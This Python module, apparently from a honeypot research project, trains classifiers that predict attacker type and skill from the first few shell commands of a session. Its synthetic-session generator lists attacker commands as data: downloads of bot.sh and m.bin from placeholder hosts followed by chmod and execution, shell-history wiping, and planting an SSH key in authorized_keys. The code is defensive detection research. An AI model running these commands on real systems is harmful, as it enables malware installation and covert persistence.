"""Stage 3 (CO3): Early-session attacker type and skill classification from first k commands.

Evaluates CART (Decision Tree), Naive Bayes (GaussianNB), and a small MLP across
prefix lengths k = 3, 5, 10 using stratified train/test splits and 5-fold stratified
cross-validation, with zero leakage from commands beyond k.

Supports both:
  1. Real-only evaluation on parsed CyberLab sessions.
  2. Hybrid evaluation combining real CyberLab sessions with a documented, seed-fixed
     Markov/command generator calibrated to CyberLab statistics (per Section 6).
"""

from __future__ import annotations

import argparse
import json
import os
import re
from dataclasses import asdict, dataclass
from pathlib import Path
from typing import Any, Sequence

os.environ.setdefault("MPLCONFIGDIR", "/tmp/deceptinet_mpl")

import matplotlib
matplotlib.use("Agg")
import matplotlib.pyplot as plt
import numpy as np
import pandas as pd
from sklearn.compose import ColumnTransformer
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.metrics import accuracy_score, confusion_matrix, f1_score
from sklearn.model_selection import StratifiedKFold, cross_validate, train_test_split
from sklearn.naive_bayes import GaussianNB
from sklearn.neural_network import MLPClassifier
from sklearn.pipeline import Pipeline
from sklearn.preprocessing import FunctionTransformer, StandardScaler
from sklearn.tree import DecisionTreeClassifier

from src.features import (
    PREFIX_NUMERIC_COLUMNS,
    extract_prefix_features,
    extract_session_features,
    parse_commands_json,
)
from src.profiling import run_profiling

SKILL_BUCKETS = ("low", "medium", "high")
MODEL_NAMES = ("cart", "naive_bayes", "mlp")
_IP_URL_RE = re.compile(r"https?://\d+\.\d+\.\d+\.\d+(/[^\s'\"]*)?")


def _to_dense(matrix: Any) -> np.ndarray:
    return matrix.toarray() if hasattr(matrix, "toarray") else np.asarray(matrix)


def _sanitize_command(cmd: str) -> str:
    """Replace raw IPv4 URLs from real logs with defensive placeholder domains."""
    return _IP_URL_RE.sub(r"http://example.invalid\1", cmd)


def infer_skill_bucket(row: pd.Series) -> str:
    """Assign a transparent behavioral skill bucket (low/medium/high) from full session."""
    num_cmds = float(row.get("num_commands", 0) or 0)
    unique_cats = float(row.get("unique_cmd_categories", 0) or 0)
    persist = float(row.get("cmd_persistence_count", 0) or 0)
    cleanup = float(row.get("cmd_cleanup_count", 0) or 0)
    mean_ic = float(row.get("mean_inter_command_sec", 0) or 0)
    outbound = float(row.get("num_outbound_requests", 0) or 0)
    has_dl_exec = int(row.get("has_download_or_execute", 0) or 0)

    if num_cmds <= 2 and outbound < 5:
        return "low"
    if (unique_cats >= 3 and (persist > 0 or cleanup > 0 or mean_ic >= 2.0)) or (
        num_cmds >= 9 and mean_ic >= 2.0
    ):
        return "high"
    if has_dl_exec or persist > 0 or outbound >= 5 or num_cmds >= 4:
        return "medium"
    return "low"


# Command pools calibrated to observed CyberLab sessions (Section 6 hybrid fallback)
_COMMON_EARLY_CMDS = [
    "uname -a",
    "id",
    "whoami",
    "cd /tmp",
    "pwd",
    "ls -la",
    "uname -m",
]

_ARCHETYPE_SPECS: dict[str, dict[str, Any]] = {
    "brute_forcer": {
        "protocol_probs": (0.85, 0.15),  # (ssh, telnet)
        "login_range": (4, 18),
        "login_success_prob": 0.12,
        "cmd_len_range": (0, 2),
        "inter_cmd_range": (0.15, 0.6),
        "early_pool": ["id", "uname -a", "exit"],
        "late_pool": ["exit", "whoami"],
        "download_prob": 0.0,
        "outbound_range": (0, 0),
        "skill_probs": (0.88, 0.10, 0.02),
    },
    "recon_scanner": {
        "protocol_probs": (0.80, 0.20),
        "login_range": (1, 4),
        "login_success_prob": 0.96,
        "cmd_len_range": (5, 11),
        "inter_cmd_range": (0.20, 0.95),
        "early_pool": ["uname -a", "id", "whoami", "cd /tmp", "cat /proc/cpuinfo", "lscpu"],
        "late_pool": [
            "cat /proc/cpuinfo",
            "lscpu",
            "free -m",
            "df -h",
            "ifconfig",
            "ip a",
            "netstat -ant",
            "uptime",
            "nproc",
            "cat /etc/issue",
            "ps aux",
            "arch",
        ],
        "download_prob": 0.04,
        "outbound_range": (0, 0),
        "skill_probs": (0.55, 0.40, 0.05),
    },
    "malware_dropper": {
        "protocol_probs": (0.65, 0.35),
        "login_range": (1, 3),
        "login_success_prob": 0.98,
        "cmd_len_range": (6, 12),
        "inter_cmd_range": (0.35, 1.8),
        # Mirrors real CyberLab pattern: several dir/recon commands BEFORE wget/chmod/exec
        "early_pool": ["cd /tmp", "cd /var/run", "cd /mnt", "uname -m", "uname -a", "id", "ls -la"],
        "late_pool": [
            "cd /root",
            "cd /",
            "wget http://example.invalid/bot.sh -O /tmp/bot.sh",
            "curl -s http://example.invalid/stage.sh -o /tmp/s.sh",
            "busybox wget http://example.invalid/m.bin -O /tmp/m.bin",
            "chmod +x /tmp/bot.sh",
            "chmod 777 /tmp/m.bin",
            "sh /tmp/bot.sh",
            "./m.bin",
            "rm -rf /tmp/bot.sh",
        ],
        "download_prob": 0.92,
        "outbound_range": (0, 1),
        "skill_probs": (0.15, 0.72, 0.13),
    },
    "persistence_actor": {
        "protocol_probs": (0.95, 0.05),
        "login_range": (1, 3),
        "login_success_prob": 0.98,
        "cmd_len_range": (8, 14),
        "inter_cmd_range": (0.30, 2.2),
        # Mirrors real CyberLab SSH-key persistence + history-evasion cluster
        "early_pool": ["uname -a", "id", "whoami", "cd", "pwd", "ls -la", "history -n"],
        "late_pool": [
            "unset HISTORY HISTFILE HISTSAVE",
            "export HISTFILE=/dev/null",
            "export HISTSIZE=0",
            "mkdir -p /root/.ssh",
            "rm -rf .ssh/authorized_keys",
            "touch .ssh/authorized_keys",
            "echo 'ssh-rsa PLACEHOLDER_KEY' >> /root/.ssh/authorized_keys",
            "crontab -l",
            "cat /etc/crontab",
            "history -c",
        ],
        "download_prob": 0.08,
        "outbound_range": (0, 1),
        "skill_probs": (0.05, 0.40, 0.55),
    },
    "manual_explorer": {
        "protocol_probs": (0.92, 0.08),
        "login_range": (1, 3),
        "login_success_prob": 0.98,
        "cmd_len_range": (7, 15),
        "inter_cmd_range": (2.4, 9.5),
        "early_pool": ["whoami", "id", "ls -la", "pwd", "uname -a", "cd /tmp"],
        "late_pool": [
            "cat /etc/passwd",
            "ls -la /home",
            "cat /etc/hosts",
            "ps aux",
            "netstat -tulnp",
            "env",
            "crontab -l",
            "find /home -maxdepth 2",
            "cat /var/log/auth.log",
            "df -h",
            "w",
            "last -n 5",
            "ls -la /etc/ssh",
        ],
        "download_prob": 0.15,
        "outbound_range": (0, 3),
        "skill_probs": (0.03, 0.25, 0.72),
    },
}


def generate_calibrated_synthetic_sessions(
    n_per_archetype: int = 360,
    seed: int = 42,
) -> pd.DataFrame:
    """Generate reproducible synthetic Cowrie-format sessions calibrated to CyberLab stats."""
    rng = np.random.default_rng(seed)
    rows: list[dict[str, Any]] = []
    idx_counter = 0

    for archetype, spec in _ARCHETYPE_SPECS.items():
        for _ in range(n_per_archetype):
            idx_counter += 1
            proto = "ssh" if rng.random() < spec["protocol_probs"][0] else "telnet"
            login_attempts = int(rng.integers(spec["login_range"][0], spec["login_range"][1] + 1))
            login_ok = bool(rng.random() < spec["login_success_prob"])
            login_success = 1 if login_ok else 0
            login_failed = max(0, login_attempts - login_success)
            failed_ratio = login_failed / max(login_attempts, 1)
            distinct_users = int(rng.integers(1, min(login_attempts, 6) + 1))

            if not login_ok:
                cmds: list[str] = []
            else:
                lo, hi = spec["cmd_len_range"]
                n_cmds = int(rng.integers(lo, hi + 1))
                cmds = []
                # First 1-3 commands draw from shared + early pools so k=3 has realistic overlap
                n_early = min(n_cmds, int(rng.integers(2, 4)))
                for _ in range(n_early):
                    if rng.random() < 0.35:
                        cmds.append(str(rng.choice(_COMMON_EARLY_CMDS)))
                    else:
                        cmds.append(str(rng.choice(spec["early_pool"])))
                # Subsequent commands reveal the archetype's deeper intent
                for step_i in range(n_early, n_cmds):
                    if archetype == "malware_dropper" and step_i == n_early and rng.random() < spec["download_prob"]:
                        cmds.append(str(rng.choice(spec["late_pool"][2:5])))
                    elif archetype == "malware_dropper" and step_i == n_early + 1 and rng.random() < 0.85:
                        cmds.append(str(rng.choice(spec["late_pool"][5:9])))
                    elif archetype == "persistence_actor" and step_i in {n_early, n_early + 1}:
                        cmds.append(str(rng.choice(spec["late_pool"][:7])))
                    else:
                        cmds.append(str(rng.choice(spec["late_pool"])))

            # Build relative timestamps
            t_cur = float(rng.uniform(0.3, 2.0))
            cmd_ts: list[float] = []
            ic_lo, ic_hi = spec["inter_cmd_range"]
            for c_i in range(len(cmds)):
                if c_i > 0:
                    t_cur += float(rng.uniform(ic_lo, ic_hi))
                cmd_ts.append(round(t_cur, 4))

            if len(cmd_ts) >= 2:
                deltas = [cmd_ts[i] - cmd_ts[i - 1] for i in range(1, len(cmd_ts))]
                mean_ic = float(np.mean(deltas))
            else:
                mean_ic = 0.0

            duration_sec = round((cmd_ts[-1] if cmd_ts else t_cur) + float(rng.uniform(0.4, 3.0)), 4)
            has_wget = any(("wget" in c or "curl" in c) for c in cmds)
            n_downloads = int(has_wget and rng.random() < 0.90)
            n_failed_cmds = int(rng.integers(0, 3)) if archetype == "manual_explorer" else int(rng.random() < 0.08)
            ob_lo, ob_hi = spec["outbound_range"]
            n_outbound = int(rng.integers(ob_lo, ob_hi + 1)) if ob_hi > ob_lo else ob_lo
            skill = str(rng.choice(SKILL_BUCKETS, p=spec["skill_probs"]))

            rows.append(
                {
                    "session_id": f"syn_{archetype}_{idx_counter:05d}",
                    "sensor": "calibrated-sim",
                    "protocol": proto,
                    "src_ip": f"192.0.2.{(idx_counter % 250) + 1}",
                    "src_port": int(rng.integers(32768, 61000)),
                    "dst_port": 2222 if proto == "ssh" else 2323,
                    "client_version": "SSH-2.0-OpenSSH_8.4" if proto == "ssh" else "",
                    "start_time": "",
                    "end_time": "",
                    "duration_sec": duration_sec,
                    "num_events": len(cmds) + login_attempts + 2,
                    "num_login_attempts": login_attempts,
                    "num_login_success": login_success,
                    "num_login_failed": login_failed,
                    "failed_login_ratio": round(failed_ratio, 6),
                    "distinct_usernames": distinct_users,
                    "login_succeeded": login_ok,
                    "num_commands": len(cmds),
                    "num_distinct_commands": len(set(cmds)),
                    "num_failed_commands": n_failed_cmds,
                    "mean_inter_command_sec": round(mean_ic, 4),
                    "num_file_downloads": n_downloads,
                    "num_file_uploads": 0,
                    "num_outbound_requests": n_outbound,
                    "commands_json": json.dumps(cmds),
                    "command_timestamps_json": json.dumps(cmd_ts),
                    "data_source": "synthetic_calibrated",
                    "reference_archetype": archetype,
                    "skill_bucket": skill,
                }
            )

    return pd.DataFrame(rows)


def build_hybrid_dataset(
    real_sessions_df: pd.DataFrame,
    n_synthetic_per_archetype: int = 360,
    max_real_noninteractive: int = 250,
    seed: int = 42,
) -> tuple[pd.DataFrame, pd.DataFrame, dict[str, Any]]:
    """Combine real CyberLab sessions with calibrated synthetic sessions and cluster via CO4.

    All real interactive command-bearing sessions are preserved (URLs sanitized to
    example.invalid), alongside a stratified sample of real non-interactive sessions
    and calibrated synthetic sessions. Unsupervised K-Means (CO4) discovers the
    attacker type labels used to train the CO3 classifier.
    """
    real_feat = extract_session_features(real_sessions_df.copy())
    real_feat["commands_json"] = real_feat["commands_json"].apply(
        lambda val: json.dumps([_sanitize_command(c) for c in parse_commands_json(val)])
    )
    real_feat["data_source"] = "real_cyberlab"
    real_feat["skill_bucket"] = real_feat.apply(infer_skill_bucket, axis=1)

    real_interactive = real_feat[real_feat["num_commands"] > 0].copy()
    real_noninteractive = real_feat[real_feat["num_commands"] == 0]
    if len(real_noninteractive) > max_real_noninteractive:
        real_noninteractive = real_noninteractive.sample(n=max_real_noninteractive, random_state=seed)
    real_subset = pd.concat([real_interactive, real_noninteractive], ignore_index=True)
    real_subset["reference_archetype"] = "real_cyberlab"

    syn_df = generate_calibrated_synthetic_sessions(
        n_per_archetype=n_synthetic_per_archetype,
        seed=seed,
    )
    syn_feat = extract_session_features(syn_df)

    common_cols = [c for c in syn_feat.columns if c in real_subset.columns]
    hybrid_raw = pd.concat([real_subset[common_cols], syn_feat[common_cols]], ignore_index=True)

    # Discover attacker types via CO4 PCA + K-Means (k chosen by silhouette over 4..7)
    labeled_df, profile_df, prof_res, _ = run_profiling(
        hybrid_raw,
        k_range=(4, 5, 6, 7),
        seed=seed,
    )
    summary = {
        "n_total": len(labeled_df),
        "n_real_cyberlab": int((labeled_df["data_source"] == "real_cyberlab").sum()),
        "n_real_interactive": int(
            ((labeled_df["data_source"] == "real_cyberlab") & (labeled_df["num_commands"] > 0)).sum()
        ),
        "n_synthetic_calibrated": int((labeled_df["data_source"] == "synthetic_calibrated").sum()),
        "co4_best_k": prof_res.best_k,
        "co4_silhouette": round(prof_res.best_silhouette, 4),
        "co4_davies_bouldin": round(prof_res.best_davies_bouldin, 4),
        "cluster_names": prof_res.cluster_names,
    }
    return labeled_df, profile_df, summary


def build_classifier_pipeline(model_name: str, seed: int = 42) -> Pipeline:
    """Construct a leak-free sklearn Pipeline for CART, Naive Bayes, or small MLP."""
    preprocessor = ColumnTransformer(
        transformers=[
            ("num", StandardScaler(), list(PREFIX_NUMERIC_COLUMNS)),
            (
                "txt",
                TfidfVectorizer(
                    ngram_range=(1, 2),
                    max_features=80,
                    token_pattern=r"(?u)\b[\w./+-]+\b",
                    lowercase=True,
                ),
                "prefix_text",
            ),
        ],
        remainder="drop",
    )

    if model_name == "cart":
        clf = DecisionTreeClassifier(max_depth=10, min_samples_leaf=4, random_state=seed)
        return Pipeline([("prep", preprocessor), ("clf", clf)])

    if model_name == "naive_bayes":
        clf = GaussianNB(var_smoothing=1e-2)
        return Pipeline(
            [
                ("prep", preprocessor),
                ("dense", FunctionTransformer(_to_dense, accept_sparse=True)),
                ("clf", clf),
            ]
        )

    if model_name == "mlp":
        clf = MLPClassifier(
            hidden_layer_sizes=(64, 32),
            activation="relu",
            max_iter=250,
            early_stopping=True,
            validation_fraction=0.15,
            n_iter_no_change=12,
            random_state=seed,
        )
        return Pipeline([("prep", preprocessor), ("clf", clf)])

    raise ValueError(f"Unsupported model_name: {model_name}. Expected one of {MODEL_NAMES}")


@dataclass
class ModelEvalEntry:
    task: str
    dataset: str
    k: int
    model: str
    test_accuracy: float
    test_macro_f1: float
    cv_accuracy_mean: float
    cv_accuracy_std: float
    cv_macro_f1_mean: float
    cv_macro_f1_std: float
    labels: list[str]
    confusion_matrix: list[list[int]]


def evaluate_models_across_k(
    sessions_df: pd.DataFrame,
    target_col: str,
    task_name: str,
    dataset_name: str,
    k_values: Sequence[int] = (3, 5, 10),
    model_names: Sequence[str] = MODEL_NAMES,
    cv_folds: int = 5,
    test_size: float = 0.2,
    seed: int = 42,
) -> tuple[list[ModelEvalEntry], dict[tuple[int, str], Pipeline]]:
    """Train and evaluate CART, Naive Bayes, and MLP across prefix lengths k."""
    # Filter classes with fewer than max(cv_folds, 5) samples so stratification is valid
    min_support = max(cv_folds, 5)
    counts = sessions_df[target_col].value_counts()
    valid_classes = counts[counts >= min_support].index.tolist()
    df = sessions_df[sessions_df[target_col].isin(valid_classes)].reset_index(drop=True)

    y = df[target_col].astype(str)
    labels = sorted(y.unique().tolist())
    if len(labels) < 2:
        raise ValueError(f"Need at least 2 classes with >= {min_support} samples for {target_col}")

    indices = np.arange(len(df))
    train_idx, test_idx = train_test_split(
        indices,
        test_size=test_size,
        stratify=y,
        random_state=seed,
    )
    skf = StratifiedKFold(n_splits=cv_folds, shuffle=True, random_state=seed)

    results: list[ModelEvalEntry] = []
    fitted_models: dict[tuple[int, str], Pipeline] = {}

    for k in k_values:
        X_all = extract_prefix_features(df, k=int(k))
        X_train = X_all.iloc[train_idx]
        y_train = y.iloc[train_idx]
        X_test = X_all.iloc[test_idx]
        y_test = y.iloc[test_idx]

        for mname in model_names:
            pipe = build_classifier_pipeline(mname, seed=seed)
            cv_scores = cross_validate(
                pipe,
                X_all,
                y,
                cv=skf,
                scoring={"acc": "accuracy", "f1": "f1_macro"},
                n_jobs=1,
            )

            pipe.fit(X_train, y_train)
            y_pred = pipe.predict(X_test)
            acc = float(accuracy_score(y_test, y_pred))
            mf1 = float(f1_score(y_test, y_pred, average="macro", zero_division=0))
            cm = confusion_matrix(y_test, y_pred, labels=labels).tolist()

            results.append(
                ModelEvalEntry(
                    task=task_name,
                    dataset=dataset_name,
                    k=int(k),
                    model=mname,
                    test_accuracy=round(acc, 4),
                    test_macro_f1=round(mf1, 4),
                    cv_accuracy_mean=round(float(np.mean(cv_scores["test_acc"])), 4),
                    cv_accuracy_std=round(float(np.std(cv_scores["test_acc"])), 4),
                    cv_macro_f1_mean=round(float(np.mean(cv_scores["test_f1"])), 4),
                    cv_macro_f1_std=round(float(np.std(cv_scores["test_f1"])), 4),
                    labels=labels,
                    confusion_matrix=cm,
                )
            )
            fitted_models[(int(k), mname)] = pipe

    return results, fitted_models


class EarlySessionClassifier:
    """Runtime (attacker_type, skill_bucket) predictor from the first k commands."""

    def __init__(self, k: int, type_pipeline: Pipeline, skill_pipeline: Pipeline) -> None:
        self.k = int(k)
        self.type_pipeline = type_pipeline
        self.skill_pipeline = skill_pipeline

    def predict_session(self, session_record: dict[str, Any]) -> dict[str, Any]:
        """Predict attacker type and skill bucket for a single live/simulated session."""
        df_one = pd.DataFrame([session_record])
        X_one = extract_prefix_features(df_one, k=self.k)

        pred_type = str(self.type_pipeline.predict(X_one)[0])
        pred_skill = str(self.skill_pipeline.predict(X_one)[0])

        type_probs: dict[str, float] = {}
        if hasattr(self.type_pipeline, "predict_proba"):
            probs = self.type_pipeline.predict_proba(X_one)[0]
            classes = self.type_pipeline.classes_
            type_probs = {str(c): round(float(p), 4) for c, p in zip(classes, probs)}

        return {
            "attacker_type": pred_type,
            "skill_bucket": pred_skill,
            "type_probabilities": type_probs,
        }


def save_classifier_plots(
    type_results: Sequence[ModelEvalEntry],
    skill_results: Sequence[ModelEvalEntry],
    output_dir: str | Path,
) -> dict[str, Path]:
    """Export publication-quality Accuracy/F1 vs k and confusion matrix figures."""
    out = Path(output_dir)
    out.mkdir(parents=True, exist_ok=True)
    paths: dict[str, Path] = {}

    display_names = {"cart": "CART (Decision Tree)", "naive_bayes": "Naive Bayes", "mlp": "MLP"}
    colors = {"cart": "#1f77b4", "naive_bayes": "#ff7f0e", "mlp": "#2ca02c"}

    # 1. Accuracy & Macro-F1 vs k (2 panels: Attacker Type & Skill)
    fig, axes = plt.subplots(1, 2, figsize=(11.5, 4.5), sharey=True)
    for ax, entries, title in (
        (axes[0], type_results, "Attacker Type Classification vs. Prefix k"),
        (axes[1], skill_results, "Skill Bucket Classification vs. Prefix k"),
    ):
        for mname in MODEL_NAMES:
            sub = sorted([e for e in entries if e.model == mname], key=lambda x: x.k)
            if not sub:
                continue
            ks = [e.k for e in sub]
            accs = [e.cv_accuracy_mean for e in sub]
            f1s = [e.cv_macro_f1_mean for e in sub]
            ax.plot(ks, accs, marker="o", linewidth=2, color=colors[mname], label=f"{display_names[mname]} Acc")
            ax.plot(
                ks,
                f1s,
                marker="s",
                linestyle="--",
                linewidth=1.7,
                color=colors[mname],
                alpha=0.85,
                label=f"{display_names[mname]} Macro-F1",
            )
        ax.set_xticks(sorted({e.k for e in entries}))
        ax.set_xlabel("First k Commands")
        ax.set_title(title)
        ax.set_ylim(0.0, 1.05)
        ax.grid(True, alpha=0.3)
    axes[0].set_ylabel("5-Fold Stratified CV Score")
    axes[1].legend(loc="lower right", fontsize=7.8, ncol=1)
    fig.tight_layout()
    curve_path = out / "accuracy_f1_vs_k.png"
    fig.savefig(curve_path, dpi=200)
    plt.close(fig)
    paths["accuracy_f1_vs_k"] = curve_path

    # 2. Confusion matrices across k for best model on Attacker Type
    ks_sorted = sorted({e.k for e in type_results})
    fig, axes = plt.subplots(1, len(ks_sorted), figsize=(4.8 * len(ks_sorted), 4.4))
    if len(ks_sorted) == 1:
        axes = [axes]

    for ax, k_val in zip(axes, ks_sorted):
        candidates = [e for e in type_results if e.k == k_val]
        best_e = max(candidates, key=lambda e: (e.cv_macro_f1_mean, e.test_macro_f1))
        cm = np.array(best_e.confusion_matrix, dtype=float)
        row_sums = cm.sum(axis=1, keepdims=True)
        cm_norm = np.divide(cm, np.maximum(row_sums, 1.0))

        im = ax.imshow(cm_norm, cmap="Blues", vmin=0.0, vmax=1.0)
        short_labels = [lbl.split("_", 1)[0] for lbl in best_e.labels]
        ax.set_xticks(range(len(short_labels)))
        ax.set_yticks(range(len(short_labels)))
        ax.set_xticklabels(short_labels, rotation=35, ha="right", fontsize=8)
        ax.set_yticklabels(short_labels, fontsize=8)
        ax.set_xlabel("Predicted")
        ax.set_ylabel("True")
        ax.set_title(
            f"k={k_val} ({display_names[best_e.model]})\nAcc={best_e.test_accuracy:.3f}, F1={best_e.test_macro_f1:.3f}",
            fontsize=9.5,
        )
        for i in range(cm.shape[0]):
            for j in range(cm.shape[1]):
                val = int(cm[i, j])
                color = "white" if cm_norm[i, j] > 0.5 else "black"
                ax.text(j, i, str(val), ha="center", va="center", color=color, fontsize=8)
        fig.colorbar(im, ax=ax, fraction=0.046, pad=0.04)

    fig.tight_layout()
    cm_path = out / "confusion_matrices.png"
    fig.savefig(cm_path, dpi=200)
    plt.close(fig)
    paths["confusion_matrices"] = cm_path

    return paths


def main(argv: Sequence[str] | None = None) -> int:
    parser = argparse.ArgumentParser(description="Stage 3: First-k attacker type & skill classifier.")
    parser.add_argument(
        "real_sessions_csv",
        help="Path to real CyberLab sessions/features CSV (from Stage 1 or 2).",
    )
    parser.add_argument("--seed", type=int, default=42, help="Random seed.")
    parser.add_argument(
        "--n-synthetic-per-archetype",
        type=int,
        default=360,
        help="Calibrated synthetic sessions per archetype for the hybrid split.",
    )
    parser.add_argument(
        "--results-dir",
        default="results/stage3",
        help="Directory for Stage 3 metrics, tables, and plots.",
    )
    parser.add_argument(
        "--output-hybrid",
        default="data/processed/hybrid_sessions_profiled.csv",
        help="Path to save the CO4-profiled hybrid session dataset.",
    )
    args = parser.parse_args(argv)

    real_df = pd.read_csv(args.real_sessions_csv)
    res_dir = Path(args.results_dir)
    res_dir.mkdir(parents=True, exist_ok=True)

    # 1. Real-only evaluation (k=7 CO4 clusters on the full real CyberLab dataset)
    real_labeled, _, real_prof, _ = run_profiling(real_df, k_range=[7], seed=args.seed)
    real_type_results, _ = evaluate_models_across_k(
        real_labeled,
        target_col="cluster_label",
        task_name="attacker_type",
        dataset_name="real_cyberlab_only",
        k_values=(3, 5, 10),
        seed=args.seed,
    )

    # 2. Hybrid calibrated evaluation (real CyberLab + calibrated synthetic interactive sessions)
    hybrid_df, hybrid_profiles, hybrid_summary = build_hybrid_dataset(
        real_df,
        n_synthetic_per_archetype=args.n_synthetic_per_archetype,
        seed=args.seed,
    )
    out_hybrid = Path(args.output_hybrid)
    out_hybrid.parent.mkdir(parents=True, exist_ok=True)
    hybrid_df.to_csv(out_hybrid, index=False)
    hybrid_profiles.to_csv(res_dir / "hybrid_cluster_profiles.csv", index=False)

    hybrid_type_results, _ = evaluate_models_across_k(
        hybrid_df,
        target_col="cluster_label",
        task_name="attacker_type",
        dataset_name="hybrid_calibrated",
        k_values=(3, 5, 10),
        seed=args.seed,
    )
    hybrid_skill_results, _ = evaluate_models_across_k(
        hybrid_df,
        target_col="skill_bucket",
        task_name="skill_bucket",
        dataset_name="hybrid_calibrated",
        k_values=(3, 5, 10),
        seed=args.seed,
    )

    # Save CSV summary tables
    def _entries_to_df(entries: Sequence[ModelEvalEntry]) -> pd.DataFrame:
        return pd.DataFrame(
            [
                {
                    "dataset": e.dataset,
                    "task": e.task,
                    "k": e.k,
                    "model": e.model,
                    "test_accuracy": e.test_accuracy,
                    "test_macro_f1": e.test_macro_f1,
                    "cv_accuracy_mean": e.cv_accuracy_mean,
                    "cv_accuracy_std": e.cv_accuracy_std,
                    "cv_macro_f1_mean": e.cv_macro_f1_mean,
                    "cv_macro_f1_std": e.cv_macro_f1_std,
                }
                for e in entries
            ]
        )

    type_table = pd.concat(
        [_entries_to_df(hybrid_type_results), _entries_to_df(real_type_results)],
        ignore_index=True,
    )
    skill_table = _entries_to_df(hybrid_skill_results)
    type_table.to_csv(res_dir / "type_metrics_vs_k.csv", index=False)
    skill_table.to_csv(res_dir / "skill_metrics_vs_k.csv", index=False)

    plot_paths = save_classifier_plots(hybrid_type_results, hybrid_skill_results, res_dir)

    metrics_payload = {
        "seed": args.seed,
        "real_only_summary": {
            "n_sessions": real_prof.n_sessions,
            "co4_k": real_prof.best_k,
            "co4_silhouette": round(real_prof.best_silhouette, 4),
            "cluster_names": real_prof.cluster_names,
            "note": "Classes with <5 sessions excluded from 5-fold stratified CV.",
        },
        "hybrid_summary": hybrid_summary,
        "hybrid_attacker_type": [asdict(e) for e in hybrid_type_results],
        "hybrid_skill_bucket": [asdict(e) for e in hybrid_skill_results],
        "real_only_attacker_type": [asdict(e) for e in real_type_results],
    }
    (res_dir / "classifier_metrics.json").write_text(
        json.dumps(metrics_payload, indent=2),
        encoding="utf-8",
    )

    print("=== Hybrid Dataset CO4 Summary ===")
    print(json.dumps(hybrid_summary, indent=2))
    print("\n=== Attacker Type Classification (5-Fold CV & Held-Out Test) ===")
    print(type_table.to_string(index=False))
    print("\n=== Skill Bucket Classification (Hybrid, 5-Fold CV & Held-Out Test) ===")
    print(skill_table.to_string(index=False))
    print("\nSaved plots:", {k: str(v) for k, v in plot_paths.items()})
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
